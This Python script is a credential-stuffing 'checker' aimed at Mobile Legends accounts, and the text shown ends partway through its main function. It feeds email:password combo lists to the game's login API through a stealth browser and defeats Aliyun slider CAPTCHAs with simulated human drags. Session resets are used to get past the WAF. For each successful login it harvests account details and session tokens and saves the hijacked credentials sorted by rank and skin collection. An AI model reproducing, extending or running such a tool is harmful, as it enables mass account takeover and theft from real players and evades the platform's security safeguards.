import asyncio
import hashlib
import json
import math
import os
import random
import shutil
import time
from collections import deque
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime

from rich import box
from rich.align import Align
from rich.console import Console
from rich.layout import Layout
from rich.live import Live
from rich.panel import Panel
from rich.table import Table

if not hasattr(os, "link"):
    os.link = shutil.copy2

try:
    from cloakbrowser import launch_async
    BROWSER_OK = True
except ImportError:
    launch_async = None
    BROWSER_OK = False

try:
    from info import DeviceManager, get_player_info
    INFO_MODULE_OK = True
except Exception:
    DeviceManager = None
    get_player_info = None
    INFO_MODULE_OK = False


BASE = os.path.dirname(os.path.abspath(__file__))
OUTPUT_DIR = os.path.join(BASE, "output")
DEVICES_FILE = os.path.join(BASE, "devices.txt")
os.makedirs(OUTPUT_DIR, exist_ok=True)

API_URL = "https://accountmtapi.moba5v5.com/"
LOGIN_PAGE = "https://mtacc.moba5v5.com/v3.0/inapp/login-new"
FETCH_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/plain, */*",
    "X-Requested-With": "com.mobile.legends",
    "Referer": LOGIN_PAGE,
    "Origin": "https://mtacc.moba5v5.com",
}

MIN_CONTEXTS = 1
DEFAULT_CONTEXTS = 5
MAX_CONTEXTS = 20

DO_LOGIN_TIMEOUT = 45.0
INFO_FETCH_TIMEOUT = 20.0

MAX_RETRIES = 2                 # per-account login retries on WAF
RETRY_PAUSE = 0.4               # seconds between retries
CONTEXT_REBUILD_AFTER = 3       # consecutive WAF failures before nuking the ctx
WAF_SOLVE_ATTEMPTS = 3          # slider drag attempts before reload

_2FA_CODES = {1086, 1087, 1088, 1089, 1090}
_2FA_MSG_HINTS = (
    "needemailcode", "heademailcode", "emailcode",
    "email code", "verification code",
    "sendemailcode", "email verify", "emailverify",
)

console = Console()
INFO_EXECUTOR = ThreadPoolExecutor(max_workers=8, thread_name_prefix="info")
_active_lock = asyncio.Lock()


# ============================================================================
#  DASHBOARD
# ============================================================================
class LiveDashboard:
    def __init__(self, total):
        self.total = total
        self.checked = 0
        self.valid = 0
        self.invalid = 0
        self.twofa = 0
        self.waf = 0
        self.error = 0
        self.rebuilt = 0
        self.start_time = time.time()
        self.log_queue = deque(maxlen=7)
        self.recent_hits = deque(maxlen=6)

    def add_log(self, msg, style="white"):
        ts = datetime.now().strftime("%H:%M:%S")
        safe = str(msg).replace("[", "\\[")
        self.log_queue.append(f"[dim]{ts}[/dim] [{style}]▸ {safe}[/{style}]")

    def add_hit(self, email, role_id="SESSION", level="-", rank="FAST-AUTH"):
        safe_email = str(email).replace("[", "\\[")
        self.recent_hits.appendleft(
            f"[bold bright_green]★ {safe_email}[/bold bright_green] "
            f"[dim]│[/dim] [cyan]{role_id}[/cyan] "
            f"[dim]│[/dim] [yellow]{rank}[/yellow]"
        )

    def update_stats(self, status):
        self.checked += 1
        if status == "valid":
            self.valid += 1
        elif status == "invalid":
            self.invalid += 1
        elif status == "2fa":
            self.twofa += 1
        elif status == "waf":
            self.waf += 1
        else:
            self.error += 1

    def render(self):
        elapsed = max(time.time() - self.start_time, 0.001)
        speed = self.checked / elapsed
        remaining = max(0, self.total - self.checked)
        eta = (remaining / speed) if speed > 0 else 0
        pct = (self.checked / self.total * 100) if self.total else 0
        width = console.size.width if console.size and console.size.width else 45
        narrow = width < 76

        header = Panel(
            Align.center(
                "[bold bright_magenta]◈ BAYY DESTRUCTION // MLBB UPASS CHECKER ◈[/bold bright_magenta]\n"
                "[bold cyan]V1.3[/bold cyan] [dim]•[/dim] "
                "[bold bright_green]WAF-HARDENED[/bold bright_green] [dim]•[/dim] "
                "[yellow]SESSION RESET + RETRY[/yellow]"
            ),
            box=box.HEAVY,
            border_style="bright_magenta",
            padding=(0, 1),
        )

        stats_table = Table(show_header=False, box=box.SIMPLE, padding=(0, 1), expand=True)
        stats_table.add_column("Stat", style="bold cyan", no_wrap=True)
        stats_table.add_column("Val", style="bold white", justify="right", no_wrap=True)
        stats_table.add_row("Queued", f"{self.total:,}")
        stats_table.add_row("Done", f"{self.checked:,}")
        stats_table.add_row("Valid", f"[bold bright_green]{self.valid:,}[/bold bright_green]")
        stats_table.add_row("2FA", f"[bold bright_magenta]{self.twofa:,}[/bold bright_magenta]")
        stats_table.add_row("Invalid", f"[bold bright_red]{self.invalid:,}[/bold bright_red]")
        stats_table.add_row("WAF", f"[bold bright_yellow]{self.waf:,}[/bold bright_yellow]")
        stats_table.add_row("Errors", f"[dim]{self.error:,}[/dim]")
        stats_table.add_row("Ctx Rebuilds", f"[bold bright_blue]{self.rebuilt:,}[/bold bright_blue]")
        stats_table.add_row("Rate", f"[bold bright_cyan]{speed:.2f}/s[/bold bright_cyan]")
        stats_table.add_row(
            "Run/ETA",
            f"{int(elapsed // 60)}m{int(elapsed % 60):02d}s / "
            f"{int(eta // 60)}m{int(eta % 60):02d}s",
        )

        stats_panel = Panel(
            stats_table,
            title="[bold bright_cyan]⚡ TELEMETRY[/bold bright_cyan]",
            border_style="bright_cyan",
            box=box.ROUNDED,
            padding=(0, 1),
        )

        hits_body = (
            "\n".join(self.recent_hits)
            if self.recent_hits
            else "[dim italic]No session hits yet... watching stream[/dim italic]"
        )
        hits_panel = Panel(
            Align.left(hits_body),
            title="[bold bright_green]✦ VALID SESSIONS[/bold bright_green]",
            border_style="bright_green",
            box=box.ROUNDED,
            padding=(0, 1),
        )

        logs_body = (
            "\n".join(self.log_queue)
            if self.log_queue
            else "[dim italic]Initializing workers...[/dim italic]"
        )
        logs_panel = Panel(
            Align.left(logs_body),
            title="[bold bright_white]⌘ LIVE STREAM[/bold bright_white]",
            border_style="bright_blue",
            box=box.ROUNDED,
            padding=(0, 1),
        )

        bar_width = max(14, min(36, width - 22))
        filled = int(pct / 100 * bar_width)
        bar = (
            f"[bold bright_magenta]{'━' * filled}[/bold bright_magenta]"
            f"[bright_cyan]╸[/bright_cyan]"
            f"[dim]{'─' * max(0, bar_width - filled - 1)}[/dim]"
        )
        progress_panel = Panel(
            Align.center(
                f"{bar}  [bold white]{pct:5.1f}%[/bold white] "
                f"[dim]({self.checked}/{self.total})[/dim]"
            ),
            border_style="bright_magenta",
            box=box.ROUNDED,
            padding=(0, 1),
        )

        layout = Layout()
        if narrow:
            layout.split_column(
                Layout(header, size=4),
                Layout(stats_panel, size=14),
                Layout(hits_panel, size=9),
                Layout(logs_panel, size=10),
                Layout(progress_panel, size=3),
            )
        else:
            layout.split_column(
                Layout(header, size=4),
                Layout(name="body", size=14),
                Layout(logs_panel, size=10),
                Layout(progress_panel, size=3),
            )
            layout["body"].split_row(
                Layout(stats_panel, ratio=1),
                Layout(hits_panel, ratio=1),
            )
        return layout


# ============================================================================
#  CRYPTO / PAYLOAD
# ============================================================================
def _md5(text):
    return hashlib.md5(text.encode()).hexdigest().lower()


def _make_payload(email, password):
    md5pwd = _md5(password)
    params = {"account": email, "md5pwd": md5pwd, "country": ""}
    sign = _md5(
        "&".join(f"{k}={v}" for k, v in sorted(params.items()))
        + "&op=new_login_pwd"
    )
    return json.dumps(
        {"op": "new_login_pwd", "sign": sign, "params": params, "lang": "en"},
        separators=(",", ":"),
    )


def _dummy_payload():
    return _make_payload("waf_probe@example.com", "000000")


# ============================================================================
#  RESPONSE CLASSIFICATION
# ============================================================================
def _is_2fa_response(code, msg, inner, raw):
    try:
        if int(code) in _2FA_CODES:
            return True
    except (TypeError, ValueError):
        pass
    low = (msg or "").lower().replace(" ", "").replace("_", "")
    if low and any(h.replace(" ", "") in low for h in _2FA_MSG_HINTS):
        return True
    if isinstance(inner, dict) and inner.get("need_email_code") is True:
        return True
    if isinstance(raw, dict) and raw.get("need_email_code") is True:
        return True
    return False


def classify(text):
    if not text or not text.strip().startswith("{"):
        return ("waf", {"message": f"non_json_{len(text or '')}b"})
    try:
        data = json.loads(text)
    except Exception:
        return ("error", {"message": "json_parse_fail"})
    if not isinstance(data, dict):
        return ("error", {"message": "non_dict_json"})

    code = data.get("code", -999)
    msg = str(data.get("message") or data.get("msg") or "").strip()
    msg_low = msg.lower()
    inner = data.get("data") if isinstance(data.get("data"), dict) else {}

    if _is_2fa_response(code, msg, inner, data):
        return ("2fa", data)

    if code == 0 or msg_low == "error_success":
        guid = str(inner.get("guid") or data.get("guid") or "").strip()
        sess = str(inner.get("session") or data.get("session") or "").strip()
        if sess:
            out = dict(inner)
            if guid:
                out["guid"] = guid
            out["session"] = sess
            return ("valid", out)
        return ("error", {"message": "code_0_no_session", "guid": guid})

    try:
        code_int = int(code)
    except (TypeError, ValueError):
        code_int = None

    if code_int in (1005, 3301, 3302):
        return ("invalid", data)

    if code_int in (1013, -2, 403, 405, 429, 503) or any(
        k in msg_low for k in ("captcha", "waf", "freq")
    ):
        return ("waf", data)

    if any(
        k in msg_low
        for k in ("passwd", "password", "accountnotfound", "invalidaccount")
    ):
        return ("invalid", data)

    return ("error", data)


# ============================================================================
#  WAF / SLIDER
# ============================================================================
async def _touch(cdp, etype, x, y, keep=False):
    pts = (
        [] if keep
        else [{"x": float(x), "y": float(y), "radiusX": 6, "radiusY": 6,
               "force": 1, "id": 1}]
    )
    try:
        await cdp.send("Input.dispatchTouchEvent", {"type": etype, "touchPoints": pts})
    except Exception:
        pass


async def _human_drag(page, ctx, sx, sy, dist):
    try:
        cdp = await ctx.new_cdp_session(page)
        pts = []
        x = 0.0
        ae = dist * random.uniform(0.28, 0.40)
        for i in range(2 + int(random.random() * 2)):
            x += random.uniform(3, 7) * (1 + i * 0.6)
            if x > ae:
                x = ae
                break
            pts.append({"x": x, "d": random.uniform(10, 18)})

        nf = 4 + int(random.random() * 4)
        rem = dist - x
        for i in range(nf):
            step = rem / (nf - i) * random.uniform(0.8, 1.2)
            if step < 4 or x + step >= dist - 1:
                break
            x += step
            pts.append({"x": x, "d": random.uniform(3, 7)})

        pts.append({"x": dist + random.uniform(1.5, 4), "d": random.uniform(10, 16)})
        pts.append({"x": dist + random.uniform(-1, 1), "d": random.uniform(8, 14)})
        pts.append({"x": dist, "d": random.uniform(4, 8)})

        await _touch(cdp, "touchStart", sx, sy)
        await asyncio.sleep(random.uniform(10, 20) / 1000)
        for p in pts:
            prog = min(p["x"] / dist, 1.0) if dist > 0 else 0
            wb = 2.6 * math.sin(math.pi * prog)
            dy = wb * 0.3 if p["x"] >= dist else wb * random.uniform(0.55, 1.0)
            await _touch(cdp, "touchMove", sx + p["x"], sy + dy + random.uniform(-0.4, 0.4))
            await asyncio.sleep(p["d"] / 1000)
        await _touch(cdp, "touchEnd", sx + dist, sy, keep=True)
        return True
    except Exception:
        return False


async def _slider_present(page):
    try:
        return await page.evaluate(
            "()=>!!document.getElementById('aliyunCaptcha-sliding-slider')"
        )
    except Exception:
        return False


async def _acw_cookie_present(ctx):
    try:
        for ck in await ctx.cookies():
            if "acw" in ck.get("name", "").lower():
                return True
    except Exception:
        pass
    return False


async def solve_waf(page, ctx):
    """
    Returns True only if the WAF is genuinely cleared.
    That means: no slider element AND an acw_* cookie is present (proof that
    the aliyun challenge was solved and accepted). Returns False otherwise,
    so callers can reset the session instead of assuming "no slider = solved".
    """
    if page.is_closed():
        return False

    if not await _slider_present(page):
        # No slider element; check if we still have a valid acw cookie.
        if await _acw_cookie_present(ctx):
            return True
        # No slider AND no acw cookie -> likely an interstitial / pre-challenge.
        # Treat as unsolved so the caller resets.
        return False

    await asyncio.sleep(0.2)
    try:
        slider_box = await page.evaluate(
            """()=>{
            const s=document.getElementById('aliyunCaptcha-sliding-slider');
            if(!s) return null;
            const r=s.getBoundingClientRect();
            const w=s.closest('#aliyunCaptcha-sliding-wrapper')||s.parentElement;
            const pr=w?w.getBoundingClientRect():r;
            return {x:r.x,y:r.y,w:r.width,h:r.height,mt:pr.width-r.width};
        }"""
        )
    except Exception:
        return False

    if not slider_box or slider_box.get("w", 0) <= 5:
        return False

    await _human_drag(
        page, ctx,
        slider_box["x"] + slider_box["w"] / 2,
        slider_box["y"] + slider_box["h"] / 2,
        slider_box.get("mt", 280),
    )
    await asyncio.sleep(1.2)

    # Confirm: slider gone AND acw cookie present.
    if await _slider_present(page):
        return False
    return await _acw_cookie_present(ctx)


# ============================================================================
#  SESSION WARMUP / RESET
# ============================================================================
async def _route_filter(route):
    req = route.request
    if API_URL in req.url:
        await route.continue_()
        return
    if req.resource_type in ("image", "media", "font"):
        await route.abort()
        return
    await route.continue_()


async def warm_context(page, ctx):
    try:
        await ctx.route("**/*", _route_filter)
        await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=12000)
        await asyncio.sleep(0.8)
        await page.evaluate(
            f"()=>{{fetch('{API_URL}',{{method:'POST',credentials:'include',"
            f"headers:{json.dumps(FETCH_HEADERS)},"
            f"body:{json.dumps(_dummy_payload())}}}).catch(()=>{{}})}}"
        )
        await asyncio.sleep(0.4)
        await solve_waf(page, ctx)
    except Exception:
        pass


async def reset_session(page, ctx, wid=0, dashboard=None):
    """
    Nuke the poisoned session so the next attempt hits a fresh challenge.
    Clears cookies + storage, then re-warms by navigating back to the
    login page and (best-effort) re-solving the WAF.
    """
    try:
        if page is not None and not page.is_closed():
            await page.evaluate(
                "()=>{try{if(window.__loginAbort)window.__loginAbort.abort()}catch(e){};"
                "try{delete window.__loginPromise;delete window.__loginAbort}catch(e){};"
                "try{localStorage.clear();sessionStorage.clear()}catch(e){}}"
            )
    except Exception:
        pass
    try:
        if ctx is not None:
            await ctx.clear_cookies()
    except Exception:
        pass

    if dashboard:
        dashboard.add_log(f"[W{wid}] Session reset", "cyan")

    try:
        if page is not None and not page.is_closed():
            await page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=12000)
            await asyncio.sleep(0.6)
            await solve_waf(page, ctx)
    except Exception:
        pass


async def rebuild_context(browser, old_ctx, wid, dashboard):
    """Close the poisoned context and open a fresh one."""
    try:
        if old_ctx is not None:
            await old_ctx.close()
    except Exception:
        pass
    ctx = await browser.new_context(has_touch=True)
    page = await ctx.new_page()
    page.set_default_timeout(12000)
    await warm_context(page, ctx)
    if dashboard:
        dashboard.add_log(f"[W{wid}] Context rebuilt", "bold bright_blue")
        dashboard.rebuilt += 1
    return ctx, page


# ============================================================================
#  LOGIN
# ============================================================================
async def _do_login_inner(page, ctx, email, password):
    body = _make_payload(email, password)
    promise_js = (
        f"fetch('{API_URL}',{{method:'POST',credentials:'include',"
        f"headers:{json.dumps(FETCH_HEADERS)},body:{json.dumps(body)}}})"
        ".then(r=>r.text()).catch(e=>'FETCH_ERR:'+e);"
    )

    async def inject_promise():
        try:
            await page.evaluate(f"()=>{{ window.__loginPromise = {promise_js} }}")
        except Exception:
            pass

    await inject_promise()
    txt = ""
    drag_attempt = 0

    for _ in range(45):
        try:
            if not await page.evaluate("()=>!!window.__loginPromise"):
                await inject_promise()

            if await _slider_present(page):
                drag_attempt += 1
                if drag_attempt <= WAF_SOLVE_ATTEMPTS:
                    solved = await solve_waf(page, ctx)
                    if solved:
                        # Re-issue the fetch now that the WAF is clear.
                        await inject_promise()
                    await asyncio.sleep(0.6)
                else:
                    # Too many failed drags -> reset the session entirely
                    # instead of reloading the page (which keeps the same
                    # poisoned cookies).
                    await reset_session(page, ctx)
                    await inject_promise()
                    drag_attempt = 0
                    continue
        except Exception:
            pass

        try:
            res = await page.evaluate(
                """async()=>{
                if(!window.__loginPromise) return '__PENDING__';
                const timeout = new Promise(r=>setTimeout(()=>r('__PENDING__'),50));
                return await Promise.race([window.__loginPromise, timeout]);
            }"""
            )
            if res and res != "__PENDING__":
                txt = res
                break
        except Exception:
            pass
        await asyncio.sleep(0.2)

    try:
        await page.evaluate("()=>{delete window.__loginPromise}")
    except Exception:
        pass

    if not txt:
        return ("error", {"message": "timeout"})
    if txt.startswith("FETCH_ERR"):
        return ("error", {"message": txt[:40]})
    return classify(txt)


async def do_login(page, ctx, email, password):
    try:
        return await asyncio.wait_for(
            _do_login_inner(page, ctx, email, password),
            timeout=DO_LOGIN_TIMEOUT,
        )
    except asyncio.TimeoutError:
        return ("error", {"message": "do_login_hard_timeout"})
    except Exception as exc:
        return ("error", {"message": f"{type(exc).__name__}: {str(exc)[:60]}"})


# ============================================================================
#  INFO FETCHING
# ============================================================================
def fetch_info(guid, sess, dm):
    if not INFO_MODULE_OK or not get_player_info:
        return {"status": "error", "reason": "info.py not imported"}
    if not dm or not getattr(dm, "devices", None):
        return {"status": "error", "reason": "DeviceManager unavailable"}
    try:
        g = int(guid)
    except (TypeError, ValueError):
        return {"status": "error", "reason": f"bad_guid:{guid!r}"}
    if not sess:
        return {"status": "error", "reason": "no_session"}
    try:
        res = get_player_info(g, sess, dm)
        if not res:
            return {"status": "error", "reason": "get_player_info returned None/empty"}
        return res
    except Exception as exc:
        return {"status": "error", "reason": f"{type(exc).__name__}: {exc}"}


# ============================================================================
#  FORMATTERS
# ============================================================================
def _info_fields(info):
    info = info if isinstance(info, dict) else {}
    d = info.get("data", {}) or {}
    bi = d.get("basic_info", {}) or {}
    gi = d.get("game_info", {}) or {}
    ci = d.get("collector_info", {}) or {}
    si = d.get("security_info", {}) or {}
    return info, d, bi, gi, ci, si


def format_pipe_hit(email, password, info, guid="", sess=""):
    if info and info.get("status") == "success":
        info_top, d, bi, gi, ci, si = _info_fields(info)
        role_id = info_top.get("role_id") or bi.get("player_id") or "?"
        zone_id = info_top.get("zone_id") or bi.get("server") or "?"
        level = bi.get("level", "?")
        skin = gi.get("skin_count") or bi.get("skin_count") or d.get("skin_count", "?")
        collection = ci.get("collector_tier", "No Tier")
        rank = gi.get("current_rank", "Unknown")
        region = bi.get("region") or gi.get("region") or d.get("region", "?")
        last_login = (
            bi.get("last_login") or gi.get("last_login")
            or d.get("last_login", "?")
        )
        dev_id = info_top.get("device_id") or "?"
        banned = info_top.get("banned", False)
        return (
            f"{email}:{password} | Roleid: {role_id} | Zoneid: {zone_id} | "
            f"Level: {level} | Skin: {skin} | Collection: {collection} | "
            f"Rank: {rank} | Region: {region} | Last login: {last_login} | "
            f"DeviceID: {dev_id} | Banned: {banned}"
        )

    g = (info or {}).get("guid") or guid or "?"
    s = (info or {}).get("session") or sess or "?"
    reason = (info or {}).get("reason") or "info_unavailable"
    return f"{email}:{password} | GUID: {g} | Session: {s} | Info: SESSION_ONLY ({reason})"


def _write_append(path, content):
    parent = os.path.dirname(path)
    if parent:
        os.makedirs(parent, exist_ok=True)
    with open(path, "a", encoding="utf-8") as f:
        f.write(content)


def save_result_files(email, password, info, guid="", sess=""):
    try:
        fl = f"USERNAME:PASS -> {email}:{password}\n"
        rank_str = "Unknown"
        collector_str = "No Tier"

        if info and info.get("status") == "success":
            info_top, d, bi, gi, ci, si = _info_fields(info)
            rank_str = gi.get("current_rank", "Unknown")
            collector_str = ci.get("collector_tier", "No Tier")
            is_banned = info_top.get("banned", False)
            ban_reason = (info_top.get("ban_info") or {}).get("ban_reason", "")
            ban_status = f"BANNED ({ban_reason})" if is_banned else "CLEAN"
            binds = info_top.get("binds") or {}
            bind_str = " | ".join(f"{k}: {v}" for k, v in binds.items()) if binds else "None"

            fl += f"  -NICKNAME: {bi.get('nickname')}\n"
            fl += f"  -ZONE: {info_top.get('zone_id') or bi.get('server')}\n"
            fl += f"  -ROLE: {info_top.get('role_id') or bi.get('player_id')}\n"
            fl += f"  -RANK: {rank_str}\n"
            fl += f"  -COLLECTORS: {collector_str}\n"
            fl += f"  -BANNED STATUS: {ban_status}\n"
            fl += f"  -V2L: {si.get('v2l_status')}\n"
            fl += f"  -UNCENSORED BINDINGS: {bind_str}"
        elif info and info.get("status") == "session_only":
            fl += f"  -GUID: {info.get('guid') or guid or '?'}\n"
            fl += f"  -SESSION: {info.get('session') or sess or '?'}\n"
            fl += (
                f"  -INFO STATUS: SESSION_ONLY "
                f"({info.get('reason', 'unknown')})"
            )
        elif guid or sess:
            fl += f"  -GUID: {guid or '?'}\n"
            fl += f"  -SESSION: {sess or '?'}\n"
            fl += "  -INFO STATUS: SESSION_ONLY (info_fetch_failed)"
        else:
            fl += "  -INFO STATUS: NO_SESSION"

        _write_append(os.path.join(OUTPUT_DIR, "valid.txt"), fl + "\n\n")
        _write_append(
            os.path.join(OUTPUT_DIR, "hits_pipe.txt"),
            format_pipe_hit(email, password, info, guid, sess) + "\n",
        )

        if rank_str and rank_str != "Unknown":
            safe_rank = str(rank_str).split()[0].replace("/", "_").replace("\\", "_")
            _write_append(
                os.path.join(OUTPUT_DIR, "Ranks", f"{safe_rank}.txt"),
                fl + "\n\n",
            )

        if collector_str and collector_str != "No Tier":
            safe_col = str(collector_str).split()[0].replace("/", "_").replace("\\", "_")
            _write_append(
                os.path.join(OUTPUT_DIR, "Collectors", f"{safe_col}.txt"),
                fl + "\n\n",
            )

        return f"SAVED: {email}"
    except Exception as exc:
        return f"SAVE ERROR: {type(exc).__name__}: {str(exc)[:40]}"


# ============================================================================
#  WORKERS
# ============================================================================
async def login_worker(wid, combo_q, info_q, browser, dashboard, active_login_workers):
    ctx = None
    page = None
    consecutive_waf = 0

    try:
        await asyncio.sleep(min(wid * 0.15, 2.5))
        ctx = await browser.new_context(has_touch=True)
        page = await ctx.new_page()
        page.set_default_timeout(12000)
        await warm_context(page, ctx)

        while True:
            try:
                email, password = combo_q.get_nowait()
            except asyncio.QueueEmpty:
                break

            dashboard.add_log(f"Checking {email}", "yellow")

            # ---- per-account retry loop on WAF ----------------------------
            final_status = None
            final_data = {}
            had_waf = False

            for attempt in range(1, MAX_RETRIES + 1):
                status, data = await do_login(page, ctx, email, password)
                data = data if isinstance(data, dict) else {}

                if status in ("valid", "2fa", "invalid"):
                    final_status, final_data = status, data
                    break

                # WAF or error: reset and retry
                had_waf = True
                final_status, final_data = status, data

                if attempt < MAX_RETRIES:
                    dashboard.add_log(
                        f"[W{wid}] WAF on {email} — reset+retry ({attempt}/{MAX_RETRIES})",
                        "yellow",
                    )
                    await reset_session(page, ctx, wid, dashboard)
                    await asyncio.sleep(RETRY_PAUSE + random.uniform(0.05, 0.2))

            status, data = final_status or "error", final_data

            # ---- handle result --------------------------------------------
            if status == "valid":
                consecutive_waf = 0
                guid = str(data.get("guid") or "")
                sess = str(data.get("session") or "")
                _write_append(
                    os.path.join(OUTPUT_DIR, "valid_sessions.txt"),
                    f"{email}:{password} | guid={guid} | session={sess}\n",
                )
                await info_q.put((email, password, guid, sess))
                suffix = " (WAF retried)" if had_waf else ""
                dashboard.add_log(
                    f"HIT (raw) → {email}{suffix} (enriching…)", "bold bright_green"
                )
                dashboard.update_stats("valid")

            elif status == "2fa":
                consecutive_waf = 0
                dashboard.add_log(f"2FA: {email}", "bold bright_magenta")
                dashboard.update_stats("2fa")
                _write_append(
                    os.path.join(OUTPUT_DIR, "2fa.txt"),
                    f"{email}:{password}\n",
                )

            elif status == "invalid":
                consecutive_waf = 0
                dashboard.add_log(f"Invalid: {email}", "red")
                dashboard.update_stats("invalid")
                _write_append(
                    os.path.join(OUTPUT_DIR, "invalid.txt"),
                    f"{email}:{password}\n",
                )

            else:
                # waf or error — final after retries
                msg = str(data.get("message", "?"))[:60]
                if status == "waf":
                    consecutive_waf += 1
                    dashboard.add_log(
                        f"WAF exhausted: {email} ({msg})", "bright_yellow"
                    )
                    dashboard.update_stats("waf")
                else:
                    dashboard.add_log(
                        f"Error: {email} ({msg})", "dim"
                    )
                    dashboard.update_stats("error")
                _write_append(
                    os.path.join(OUTPUT_DIR, "errors.txt"),
                    f"{email}:{password} | {status}: {msg}\n",
                )

            # ---- rebuild poisoned context if WAF keeps winning ----------
            if consecutive_waf >= CONTEXT_REBUILD_AFTER:
                dashboard.add_log(
                    f"[W{wid}] {consecutive_waf} consecutive WAFs — rebuilding context",
                    "bold bright_blue",
                )
                try:
                    ctx, page = await rebuild_context(browser, ctx, wid, dashboard)
                except Exception as exc:
                    dashboard.add_log(
                        f"[W{wid}] Rebuild failed: {type(exc).__name__}: {str(exc)[:40]}",
                        "red",
                    )
                    break
                consecutive_waf = 0

            await asyncio.sleep(random.uniform(0.35, 0.85))

    except asyncio.CancelledError:
        raise
    except Exception as exc:
        dashboard.add_log(
            f"Worker {wid} error: {type(exc).__name__}: {str(exc)[:30]}", "red"
        )
    finally:
        for obj in (page, ctx):
            if obj is not None:
                try:
                    await obj.close()
                except Exception:
                    pass
        with _active_lock:
            active_login_workers[0] = max(0, active_login_workers[0] - 1)


async def info_worker(wid, info_q, combo_q, dashboard, executor, dm, active_login_workers):
    loop = asyncio.get_running_loop()
    while True:
        try:
            email, password, guid, sess = info_q.get_nowait()
        except asyncio.QueueEmpty:
            with _active_lock:
                login_done = active_login_workers[0] == 0
            if login_done and combo_q.empty() and info_q.empty():
                return
            await asyncio.sleep(0.25)
            continue

        dashboard.add_log(f"Fetching Info: {email} (guid:{guid})", "cyan")

        info = None
        try:
            info = await asyncio.wait_for(
                loop.run_in_executor(executor, fetch_info, guid, sess, dm),
                timeout=INFO_FETCH_TIMEOUT,
            )
        except asyncio.TimeoutError:
            info = {"status": "error", "reason": f"timeout_{int(INFO_FETCH_TIMEOUT)}s"}
        except Exception as exc:
            info = {"status": "error", "reason": f"{type(exc).__name__}: {exc}"}

        if (not info or info.get("status") != "success") and guid and sess:
            reason = (info or {}).get("reason", "unknown") if isinstance(info, dict) else "unknown"
            info = {
                "status": "session_only",
                "guid": guid,
                "session": sess,
                "reason": reason,
            }

        if info and info.get("status") == "success":
            info_top, d, bi, gi, ci, si = _info_fields(info)
            dashboard.add_hit(
                email,
                bi.get("player_id") or info_top.get("role_id", "?"),
                bi.get("level", "?"),
                gi.get("current_rank", "?"),
            )
            dashboard.add_log(f"Info OK: {email}", "green")
        elif info and info.get("status") == "session_only":
            dashboard.add_log(
                f"Info partial (session_only): {email} ({info.get('reason', '?')})",
                "yellow",
            )
            dashboard.add_hit(email, "SESSION", "-", "SESSION-ONLY")
        else:
            reason = (info or {}).get("reason", "none") if isinstance(info, dict) else "none"
            dashboard.add_log(
                f"Info FAILED ({email}): {str(reason)[:45]}", "red"
            )

        save_msg = save_result_files(email, password, info, guid=guid, sess=sess)
        dashboard.add_log(
            save_msg, "bold green" if "SAVED" in save_msg else "red"
        )
        info_q.task_done()


# ============================================================================
#  MAIN
# ============================================================================
async def main():
    os.system("cls" if os.name == "nt" else "clear")

    if not BROWSER_OK or launch_async is None:
        console.print(
            Panel(
                "[bold bright_red]cloakbrowser is not installed.[/bold bright_red]\n"
                "Run: [cyan]pip install cloakbrowser[/cyan]",
                border_style="bright_red",
                box=box.ROUNDED,
            )
        )
        return

    console.print(
        Panel(
            Align.center(
                "[bold bright_magenta]◈ BAYY DESTRUCTION // MLBB UPASS CHECKER ◈[/bold bright_magenta]\n"
                "[cyan]WAF-HARDENED[/cyan] "
                "[dim]•[/dim] "
                "[bright_green]SESSION RESET + RETRY[/bright_green]"
            ),
            box=box.DOUBLE,
            border_style="bright_magenta",
            padding=(0, 2),
        )
    )

    combo_path = (
        console.input(
            "[bold bright_cyan]  ❯[/bold bright_cyan] "
            "[white]Combo File[/white] [dim](combo.txt)[/dim] : "
        ).strip()
        or "combo.txt"
    )
    if not os.path.isabs(combo_path):
        combo_path = os.path.join(BASE, combo_path)
    if not os.path.exists(combo_path):
        console.print(
            f"[bold bright_red]  [!] File not found: {combo_path}[/bold bright_red]"
        )
        return

    try:
        num_contexts = int(
            console.input(
                f"[bold bright_cyan]  ❯[/bold bright_cyan] "
                f"[white]Contexts ({MIN_CONTEXTS}-{MAX_CONTEXTS})[/white] "
                f"[dim]({DEFAULT_CONTEXTS})[/dim] : "
            ).strip()
            or DEFAULT_CONTEXTS
        )
    except ValueError:
        num_contexts = DEFAULT_CONTEXTS
    num_contexts = max(MIN_CONTEXTS, min(num_contexts, MAX_CONTEXTS))

    headless = (
        console.input(
            "[bold bright_cyan]  ❯[/bold bright_cyan] "
            "[white]Headless (y/n)[/white] [dim](y)[/dim] : "
        ).strip().lower()
        or "y"
    ) == "y"

    skip_checked = (
        console.input(
            "[bold bright_cyan]  ❯[/bold bright_cyan] "
            "[white]Skip checked (y/n)[/white] [dim](y)[/dim] : "
        ).strip().lower()
        or "y"
    ) == "y"

    combo_queue = asyncio.Queue()
    info_queue = asyncio.Queue()

    done_emails = set()
    if skip_checked:
        for fname in ("valid.txt", "invalid.txt", "errors.txt", "2fa.txt"):
            fpath = os.path.join(OUTPUT_DIR, fname)
            if not os.path.exists(fpath):
                continue
            with open(fpath, "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    if line.startswith("USERNAME:PASS -> "):
                        done_emails.add(
                            line.split(" -> ", 1)[1].split(":", 1)[0].strip().lower()
                        )
                    elif line and not line.startswith("  ") and ":" in line:
                        done_emails.add(line.split(":", 1)[0].strip().lower())

    skipped = 0
    with open(combo_path, "r", encoding="utf-8", errors="ignore") as f:
        for ln in f:
            ln = ln.lstrip("\ufeff").strip()
            if ":" not in ln:
                continue
            acc, pwd = ln.split(":", 1)
            acc = acc.strip()
            if not acc:
                continue
            if acc.lower() in done_emails:
                skipped += 1
                continue
            combo_queue.put_nowait((acc, pwd.strip()))

    console.print(
        f"\n[bold bright_green]  [*] Loaded {combo_queue.qsize()} combos.[/bold bright_green]"
    )
    if skip_checked and skipped > 0:
        console.print(
            f"[bold bright_yellow]  [*] Skipped {skipped} already checked accounts.[/bold bright_yellow]"
        )
    elif not skip_checked:
        console.print("[cyan]  [*] Re-checking all accounts (skip disabled).[/cyan]")

    if combo_queue.qsize() == 0:
        console.print("[bold bright_yellow]  [*] Nothing to check.[/bold bright_yellow]")
        return

    dm = None
    if INFO_MODULE_OK and DeviceManager:
        dm_path = DEVICES_FILE if os.path.isfile(DEVICES_FILE) else None
        try:
            dm = DeviceManager(dm_path)
            src = "devices.txt" if dm_path else "built-in fallback"
            console.print(
                f"[bold bright_green]  [*] DeviceManager loaded "
